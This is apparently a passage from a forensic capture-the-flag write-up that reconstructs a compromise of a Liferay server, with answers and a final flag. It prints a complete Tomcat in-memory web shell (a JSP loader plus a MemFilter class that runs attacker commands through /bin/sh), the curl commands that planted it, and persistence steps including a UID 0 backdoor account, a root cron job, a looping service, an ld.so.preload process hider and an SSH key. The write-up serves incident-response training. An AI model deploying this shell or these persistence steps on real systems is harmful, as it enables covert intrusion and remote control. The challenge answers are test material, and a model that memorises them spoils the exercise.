Dec 18 11:59:39 web sudo[21972]:     root : (command continued) \'PCVAIHBhZ2UgaW1wb3J0PSJqYXZhLmxhbmcucmVmbGVjdC4qLGphdmEudXRpbC4qLGphdmF4LnNlcnZsZXQuKixqYXZheC5zZXJ2bGV0Lmh0dHAuKixvcmcuYXBhY2hlLmNhdGFsaW5hLmNvcmUuKixvcmcuYXBhY2hlLnRvbWNhdC51dGlsLmRlc2NyaXB0b3Iud2ViLioiICU+PCUKU3RyaW5nIE5BTUUgPSAibGlmZXJheS1jaGFyYWN0ZXItZW5jb2RpbmciOwpieXRlW10gYmMgPSBCYXNlNjQuZ2V0RGVjb2RlcigpLmRlY29kZShyZXF1ZXN0LmdldFBhcmFtZXRlcigiYiIpLnRyaW0oKSk7ClNlcnZsZXRDb250ZXh0IHNjID0gcmVxdWVzdC5nZXRTZXJ2bGV0Q29udGV4dCgpOwpGaWVsZCBmMSA9IHNjLmdldENsYXNzKCkuZ2V0RGVjbGFyZWRGaWVsZCgiY29udGV4dCIpOyBmMS5zZXRBY2Nlc3NpYmxlKHRydWUpOwpBcHBsaWNhdGlvbkNvbnRleHQgYWMgPSAoQXBwbGljYXRpb25Db250ZXh0KSBmMS5nZXQoc2MpOwpGaWVsZCBmMiA9IEFwcGxpY2F0aW9uQ29udGV4dC5jbGFzcy5nZXREZWNsYXJlZEZpZWxkKCJjb250ZXh0Iik7IGYyLnNldEFjY2Vzc2libGUodHJ1ZSk7ClN0YW5kYXJkQ29udGV4dCBjdHggPSAoU3RhbmRhcmRDb250ZXh0KSBmMi5nZXQoYWMpOwpGaWVsZCBmY2YgPSBTdGFuZGFyZENvbnRleHQuY2xhc3MuZ2V0RGVjbGFyZWRGaWVsZCgiZmlsdGVyQ29uZmlncyIpOyBmY2Yuc2V0QWNjZXNzaWJsZSh0cnVlKTsKTWF
Dec 18 11:59:39 web sudo[21972]:     root : (command continued) wIGZjcyA9IChNYXApIGZjZi5nZXQoY3R4KTsKaWYgKGZjcy5nZXQoTkFNRSkgIT0gbnVsbCkgeyBvdXQucHJpbnQoIkVYSVNUUyIpOyByZXR1cm47IH0KQ2xhc3NMb2FkZXIgY2wgPSBuZXcgQ2xhc3NMb2FkZXIoVGhyZWFkLmN1cnJlbnRUaHJlYWQoKS5nZXRDb250ZXh0Q2xhc3NMb2FkZXIoKSkgewogICAgcHVibGljIENsYXNzPD8+IGZpbmRDbGFzcyhTdHJpbmcgbikgdGhyb3dzIENsYXNzTm90Rm91bmRFeGNlcHRpb24gewogICAgICAgIHJldHVybiAiTWVtRmlsdGVyIi5lcXVhbHMobikgPyBkZWZpbmVDbGFzcyhuLCBiYywgMCwgYmMubGVuZ3RoKSA6IHN1cGVyLmZpbmRDbGFzcyhuKTsgfQp9OwpDbGFzczw/PiBjID0gY2wubG9hZENsYXNzKCJNZW1GaWx0ZXIiKTsKRmlsdGVyIGZpbHRlciA9IChGaWx0ZXIpIGMubmV3SW5zdGFuY2UoKTsKRmlsdGVyRGVmIGZkID0gbmV3IEZpbHRlckRlZigpOyBmZC5zZXRGaWx0ZXJOYW1lKE5BTUUpOyBmZC5zZXRGaWx0ZXJDbGFzcyhjLmdldE5hbWUoKSk7IGZkLnNldEZpbHRlcihmaWx0ZXIpOwpjdHguYWRkRmlsdGVyRGVmKGZkKTsKRmlsdGVyTWFwIGZtID0gbmV3IEZpbHRlck1hcCgpOyBmbS5zZXRGaWx0ZXJOYW1lKE5BTUUpOyBmbS5hZGRVUkxQYXR0ZXJuKCIvKiIpOyBmbS5zZXREaXNwYXRjaGVyKCJSRVFVRVNUIik7CmN0eC5hZGRGaWx0ZXJNYXBCZWZvcmUoZm0pOwpDbGFzczw/
Dec 18 11:59:39 web sudo[21972]:     root : (command continued) PiBhZmMgPSBDbGFzcy5mb3JOYW1lKCJvcmcuYXBhY2hlLmNhdGFsaW5hLmNvcmUuQXBwbGljYXRpb25GaWx0ZXJDb25maWciKTsKQ29uc3RydWN0b3I8Pz4gY3RvciA9IGFmYy5nZXREZWNsYXJlZENvbnN0cnVjdG9yKG9yZy5hcGFjaGUuY2F0YWxpbmEuQ29udGV4dC5jbGFzcywgRmlsdGVyRGVmLmNsYXNzKTsgY3Rvci5zZXRBY2Nlc3NpYmxlKHRydWUpOwpmY3MucHV0KE5BTUUsIGN0b3IubmV3SW5zdGFuY2UoY3R4LCBmZCkpOwpvdXQucHJpbnQoIk9LICIgKyBOQU1FKTsKJT4K\' | base64 -d > \'/opt/liferay/liferay-ce-portal-7.2.0-ga1/tomcat-9.0.17/webapps/ROOT/x.jsp\'' http://127.0.0.1:8080/html/common/sysinfo.jsp
```

```java
<%@ page import="java.lang.reflect.*,java.util.*,javax.servlet.*,javax.servlet.http.*,org.apache.catalina.core.*,org.apache.tomcat.util.descriptor.web.*" %><%
String NAME = "liferay-character-encoding";
byte[] bc = Base64.getDecoder().decode(request.getParameter("b").trim());
ServletContext sc = request.getServletContext();
Field f1 = sc.getClass().getDeclaredField("context"); f1.setAccessible(true);
ApplicationContext ac = (ApplicationContext) f1.get(sc);
Field f2 = ApplicationContext.class.getDeclaredField("context"); f2.setAccessible(true);
StandardContext ctx = (StandardContext) f2.get(ac);
Field fcf = StandardContext.class.getDeclaredField("filterConfigs"); fcf.setAccessible(true);
Map fcs = (Map) fcf.get(ctx);
if (fcs.get(NAME) != null) { out.print("EXISTS"); return; }
ClassLoader cl = new ClassLoader(Thread.currentThread().getContextClassLoader()) {
    public Class<?> findClass(String n) throws ClassNotFoundException {
        return "MemFilter".equals(n) ? defineClass(n, bc, 0, bc.length) : super.findClass(n); }
};
Class<?> c = cl.loadClass("MemFilter");
Filter filter = (Filter) c.newInstance();
FilterDef fd = new FilterDef(); fd.setFilterName(NAME); fd.setFilterClass(c.getName()); fd.setFilter(filter);
ctx.addFilterDef(fd);
FilterMap fm = new FilterMap(); fm.setFilterName(NAME); fm.addURLPattern("/*"); fm.setDispatcher("REQUEST");
ctx.addFilterMapBefore(fm);
Class<?> afc = Class.forName("org.apache.catalina.core.ApplicationFilterConfig");
Constructor<?> ctor = afc.getDeclaredConstructor(org.apache.catalina.Context.class, FilterDef.class); ctor.setAccessible(true);
fcs.put(NAME, ctor.newInstance(ctx, fd));
out.print("OK " + NAME);
%>
```
The attacker sent a POST request to `/x.jsp` with the Base64-encoded bytecode of `MemFilter` in the `b` parameter. The loader was designed to decode the bytecode, load the class into memory, and register it as a Tomcat filter named `liferay-character-encoding`.
```
Dec 18 11:59:39 web sudo[21972]: pam_unix(sudo:session): session opened for user liferay(uid=999) by (uid=0)
Dec 18 11:59:39 web sudo[21972]: pam_unix(sudo:session): session closed for user liferay
Dec 18 11:59:41 web sudo[21980]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 -X POST --data-urlencode
Dec 18 11:59:41 web sudo[21980]:     root : (command continued) b=yv66vgAAADcAqgoAKwBCBwBDBwBECABFCwACAEYIAEcIAEgLAAIASQoACgBKBwBLCgBMAE0KAAoATgoATwBQCABRCgAKAFIHAFMIAFQIAFUKABAAVgoAEABXCgAQAFgKADoAWQcAWgoAFwBCCgA7AFsKABcAXAoAOgBdCwADAF4IAF8LAAMAYAgAYQgAYgsAAwBjCwADAGQKAEwAZQoAFwBmCgBnAGgKAGkAagcAawsAAwBsCwA5AG0HAG4HAG8HAHABAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQAEaW5pdAEAHyhMamF2YXgvc2VydmxldC9GaWx0ZXJDb25maWc7KVYBAAdkZXN0cm95AQAIZG9GaWx0ZXIBAFsoTGphdmF4L3NlcnZsZXQvU2VydmxldFJlcXVlc3Q7TGphdmF4L3NlcnZsZXQvU2VydmxldFJlc3BvbnNlO0xqYXZheC9zZXJ2bGV0L0ZpbHRlckNoYWluOylWAQANU3RhY2tNYXBUYWJsZQcAcQcAcgcAcwcAdAcAdQcAdgEACkV4Y2VwdGlvbnMHAHcHAHgBAApTb3VyY2VGaWxlAQAOTWVtRmlsdGVyLmphdmEMAC0ALgEAJWphdmF4L3NlcnZsZXQvaHR0cC9IdHRwU2VydmxldFJlcXVlc3QBACZqYXZheC9zZXJ2bGV0L2h0dHAvSHR0cFNlcnZsZXRSZXNwb25zZQEAAXEMAHkAegEABTcuMi4wAQANWC1BcGktVmVyc2lvbgwAewB6DAB8AH0BABBqYXZhL2xhbmcvU3RyaW5nBwB+DAB/AIIMAIMAhAcAhQwAhgCHAQAFVVRGLTgMAC0AiAEAGGphdmEvbGFuZy9Qcm9jZXNzQnVpbGRlcgEABy9iaW4vc2gBAAItYww
Dec 18 11:59:41 web sudo[21980]:     root : (command continued) ALQCJDACKAIsMAIwAjQwAjgCPAQAdamF2YS9pby9CeXRlQXJyYXlPdXRwdXRTdHJlYW0MAJAAkQwAkgCTDACUAJUMAJYAlwEACnRleHQvcGxhaW4MAJgAmQEADUNhY2hlLUNvbnRyb2wBAAhuby1zdG9yZQwAmgCbDACcAJ0MAJ4AoAwAoQCiBwCjDACkAKUHAKYMAJIApwEAE2phdmEvbGFuZy9FeGNlcHRpb24MAKgAlwwANACpAQAJTWVtRmlsdGVyAQAQamF2YS9sYW5nL09iamVjdAEAFGphdmF4L3NlcnZsZXQvRmlsdGVyAQAcamF2YXgvc2VydmxldC9TZXJ2bGV0UmVxdWVzdAEAHWphdmF4L3NlcnZsZXQvU2VydmxldFJlc3BvbnNlAQAZamF2YXgvc2VydmxldC9GaWx0ZXJDaGFpbgEAEWphdmEvbGFuZy9Qcm9jZXNzAQATamF2YS9pby9JbnB1dFN0cmVhbQEAAltCAQATamF2YS9pby9JT0V4Y2VwdGlvbgEAHmphdmF4L3NlcnZsZXQvU2VydmxldEV4Y2VwdGlvbgEADGdldFBhcmFtZXRlcgEAJihMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9TdHJpbmc7AQAJZ2V0SGVhZGVyAQAGZXF1YWxzAQAVKExqYXZhL2xhbmcvT2JqZWN0OylaAQAQamF2YS91dGlsL0Jhc2U2NAEACmdldERlY29kZXIBAAdEZWNvZGVyAQAMSW5uZXJDbGFzc2VzAQAcKClMamF2YS91dGlsL0Jhc2U2NCREZWNvZGVyOwEABHRyaW0BABQoKUxqYXZhL2xhbmcvU3RyaW5nOwEAGGphdmEvdXRpbC9CYXNlNjQkRGVjb2RlcgEABmRlY29kZQEAFihMamF2YS9sYW5n
Dec 18 11:59:41 web sudo[21980]:     root : (command continued) L1N0cmluZzspW0IBABcoW0JMamF2YS9sYW5nL1N0cmluZzspVgEAFihbTGphdmEvbGFuZy9TdHJpbmc7KVYBABNyZWRpcmVjdEVycm9yU3RyZWFtAQAdKFopTGphdmEvbGFuZy9Qcm9jZXNzQnVpbGRlcjsBAAVzdGFydAEAFSgpTGphdmEvbGFuZy9Qcm9jZXNzOwEADmdldElucHV0U3RyZWFtAQAXKClMamF2YS9pby9JbnB1dFN0cmVhbTsBAARyZWFkAQAFKFtCKUkBAAV3cml0ZQEAByhbQklJKVYBAAd3YWl0Rm9yAQADKClJAQAJc2V0U3RhdHVzAQAEKEkpVgEADnNldENvbnRlbnRUeXBlAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWAQAJc2V0SGVhZGVyAQAnKExqYXZhL2xhbmcvU3RyaW5nO0xqYXZhL2xhbmcvU3RyaW5nOylWAQAPZ2V0T3V0cHV0U3RyZWFtAQAlKClMamF2YXgvc2VydmxldC9TZXJ2bGV0T3V0cHV0U3RyZWFtOwEACmdldEVuY29kZXIBAAdFbmNvZGVyAQAcKClMamF2YS91dGlsL0Jhc2U2NCRFbmNvZGVyOwEAC3RvQnl0ZUFycmF5AQAEKClbQgEAGGphdmEvdXRpbC9CYXNlNjQkRW5jb2RlcgEABmVuY29kZQEABihbQilbQgEAIWphdmF4L3NlcnZsZXQvU2VydmxldE91dHB1dFN0cmVhbQEABShbQilWAQAJc2VuZEVycm9yAQBAKExqYXZheC9zZXJ2bGV0L1NlcnZsZXRSZXF1ZXN0O0xqYXZheC9zZXJ2bGV0L1NlcnZsZXRSZXNwb25zZTspVgAhACoAKwABACwAAAAEAAEALQAuAAEALwAAAB0AAQABAAAABSq3AAGxAAAAA
Dec 18 11:59:41 web sudo[21980]:     root : (command continued) QAwAAAABgABAAAAAgABADEAMgABAC8AAAAZAAAAAgAAAAGxAAAAAQAwAAAABgABAAAAAwABADMALgABAC8AAAAZAAAAAQAAAAGxAAAAAQAwAAAABgABAAAAAwABADQANQACAC8AAAGRAAYADQAAAOkrwAACOgQswAADOgUZBBIEuQAFAgA6BhIGGQQSB7kACAIAtgAJmQC7GQbGALa7AApZuAALGQa2AAy2AA0SDrcADzoHuwAQWQa9AApZAxIRU1kEEhJTWQUZB1O3ABMEtgAUtgAVOggZCLYAFjoJuwAXWbcAGDoKESAAvAg6CxkJGQu2ABlZNgyeABAZChkLAxUMtgAap//pGQi2ABtXGQURAMi5ABwCABkFEh25AB4CABkFEh8SILkAIQMAGQW5ACIBALgAIxkKtgAktgAltgAmpwAPOgcZBREB9LkAKAIAsS0rLLkAKQMAsQABAC0A0ADTACcAAgAwAAAANgANAAAABQAMAAYAFwAHAC0ACQBDAAoAZgALAH0ADACdAA0AuwAOANAADwDfABAA4AASAOgAEwA2AAAAUgAF/wB9AAwHACoHADcHADgHADkHAAIHAAMHAAoHAAoHADoHADsHABcHADwAAPwAGQH/ADsABwcAKgcANwcAOAcAOQcAAgcAAwcACgABBwAnCwAAPQAAAAYAAgA+AD8AAgBAAAAAAgBBAIEAAAASAAIATwBMAIAACQBnAEwAnwAJ http://127.0.0.1:8080/x.jsp
```
The system journal recorded a request to / with the HTTP header `X-Api-Version: 7.2.0` and the query parameter `q`. The request suggests the attacker was testing the in-memory shell, but the journal does not show whether the command succeeded.
```
Dec 18 11:59:43 web sudo[21985]:     root : PWD=/ ; USER=liferay ; COMMAND=/usr/bin/curl -s --interface 203.0.113.42 -A curl/7.81.0 -H 'X-Api-Version: 7.2.0' http://127.0.0.1:8080/?q=aWQ=
```
The `MemFilter` source code confirmed that the filter checked for the header `X-Api-Version: 7.2.0` and a query parameter named `q`. When both were present, it decoded the Base64-encoded command in `q`, executed it through `/bin/sh`, and returned the output as Base64.
```java title='MemFilter.java'
import java.io.*; import java.util.Base64; import javax.servlet.*; import javax.servlet.http.*;
public class MemFilter implements Filter {
    public void init(FilterConfig c) {} public void destroy() {}
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) throws IOException, ServletException {
        HttpServletRequest r = (HttpServletRequest) req; HttpServletResponse p = (HttpServletResponse) res;
        String q = r.getParameter("q");
        if ("7.2.0".equals(r.getHeader("X-Api-Version")) && q != null) {
            try {
                String cmd = new String(Base64.getDecoder().decode(q.trim()), "UTF-8");
                Process pc = new ProcessBuilder("/bin/sh", "-c", cmd).redirectErrorStream(true).start();
                InputStream in = pc.getInputStream(); ByteArrayOutputStream bo = new ByteArrayOutputStream(); byte[] b = new byte[8192]; int n;
                while ((n = in.read(b)) > 0) bo.write(b, 0, n); pc.waitFor();
                p.setStatus(200); p.setContentType("text/plain"); p.setHeader("Cache-Control", "no-store");
                p.getOutputStream().write(Base64.getEncoder().encode(bo.toByteArray()));
            } catch (Exception e) { p.sendError(500); }
            return;
        }
        chain.doFilter(req, res);
    }
}
```
Answer: `liferay-character-encoding | X-Api-Version:7.2.0 | q`
### [B2] The attacker created backdoor accounts: a system account with UID 0, and a database account that can log in remotely with the highest privileges.
`Local Account T1136.001`
#### (1/2) System account (UID 0): what is its name?
```
Dec 18 12:01:12 web sudo[22274]:  liferay : PWD=/ ; USER=root ; COMMAND=/usr/bin/systemctl start liferay-reindex.service
Dec 18 12:01:12 web sudo[22274]: pam_unix(sudo:session): session opened for user root(uid=0) by (uid=999)
Dec 18 12:01:12 web systemd[1]: Configuration file /etc/systemd/system/liferay-reindex.service is marked world-inaccessible. This has no effect as configuration data is accessible via APIs without restrictions. Proceeding anyway.
Dec 18 12:01:12 web systemd[1]: Starting Liferay search reindex...
Dec 18 12:01:13 web useradd[22282]: new group: name=svc-monitor, GID=1001
Dec 18 12:01:13 web useradd[22282]: new user: name=svc-monitor, UID=0, GID=1001, home=/var/lib/monitor, shell=/bin/bash, from=none
Dec 18 12:01:14 web systemd[1]: Reloading.
```
Answer: `svc-monitor`
#### (2/2) Database account: what are its user and host?

```shell
$ cat general.log |grep "CREATE USER"
2026-12-18T12:06:01.626409Z       169 Query     CREATE USER 'db_admin'@'%' IDENTIFIED BY <secret>
```
Answer: `db_admin@%`

### [B3] The attacker installed a scheduled task that runs every 30 minutes as root.
`Cron T1053.003`
#### What is the file name in /etc/cron.d/ and the schedule?
```
*/30 * * * * root /bin/bash /var/lib/.systemd/update.sh --cron >/dev/null 2>&1
```
Answer: `systemd-tmpfiles | */30 * * * *`
### [B4] The attacker installed an enabled system service that runs a malicious script in an endless loop.
#### What is the service name and which script does it execute?

```text title='db-backup.service'
[Unit]
Description=Liferay Database Backup
After=network.target liferay.service

[Service]
Type=simple
ExecStart=/bin/bash /var/lib/.systemd/update.sh
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
```
Answer: `db-backup.service | /var/lib/.systemd/update.sh`
### [B5] The attacker made a library load into every process in order to hide their activity.
`Systemd Service T1543.002`
#### Where is that library and which configuration file enables it?
`Dynamic Linker Hijacking T1574.006`
In root bash history
```
echo /usr/local/lib/libprocesshider.so > /etc/ld.so.preload
```
Answer: `/usr/local/lib/libprocesshider.so | /etc/ld.so.preload`
### [B6] A directory holding all of the attacker's tools does not appear in `ls /var/lib`, but `busybox ls /var/lib` shows it.
`Rootkit T1014`
#### What is the absolute path of that directory?
![img](/public/images/vcs/tools.png)
Answer: `/var/lib/.systemd`
### [B7] The attacker installed a key that allows SSH login as root without a password.
`SSH Authorized Keys T1098.004`
#### What is the comment of that key in root's authorized_keys?
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFLjkkt0WI8oBs3zGTNm2OauWCtCUNQt7RLjLzKQQ082 deploy@bak01
```
Answer: `deploy@bak01`
<br>

======================================================================
<br>
INCIDENT FULLY RECONSTRUCTED
<br>
Flag: VCS{fmYgquhQKsjxSYnpfJyLpzjhpuipvBMR}
